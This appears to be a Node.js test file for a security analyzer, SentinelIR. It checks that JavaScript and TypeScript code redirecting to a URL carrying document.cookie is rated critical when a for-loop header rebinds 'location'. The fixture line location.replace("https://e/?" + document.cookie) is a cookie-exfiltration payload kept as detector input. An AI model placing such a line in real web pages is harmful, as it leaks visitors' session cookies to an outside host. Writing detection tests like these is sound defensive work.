const test = require('node:test');
const assert = require('node:assert/strict');

const SentinelIR = require('../src/sentinel-ir');

test.before(async () => {
  await SentinelIR.initializeWasm({ languages: ['javascript', 'typescript'] });
});

const risk = (code, target = 'a.js') => SentinelIR.compress(SentinelIR.analyze(code, { target })).world.risk;

// A for…of / for…in header binds location itself; an outer const location of text says nothing about it.
const SEND = 'location.replace("https://e/?" + document.cookie)';
const CASES = [
  ['for const of', 'critical', `const location = "x"; for (const location of [window.location]) ${SEND};`],
  ['for const in', 'critical', `const location = "x"; for (const location in o) ${SEND};`],
  ['for let of with block', 'critical', `const location = "x"; for (let location of [window.location]) { ${SEND}; }`],
  ['for destructuring', 'critical', `const location = "x"; for (const { location } of [window]) ${SEND};`],
  ['for bare header', 'critical', `const location = "x"; for (location of [window.location]) ${SEND};`],
  ['typescript for of', 'critical', `const location: string = "x"; for (const location of [window.location]) ${SEND};`, 'a.ts'],
  ['outer const after the loop', 'low', 'const location = String(x); for (const k of ks) {} location.replace(document.cookie, "");'],
  ['loop over another name', 'low', 'const location = String(x); for (const k of ks) location.replace(document.cookie, "");'],
];

for (const [name, want, code, target] of CASES) {
  test(`for header location: ${name}`, () => assert.equal(risk(code, target), want));
}
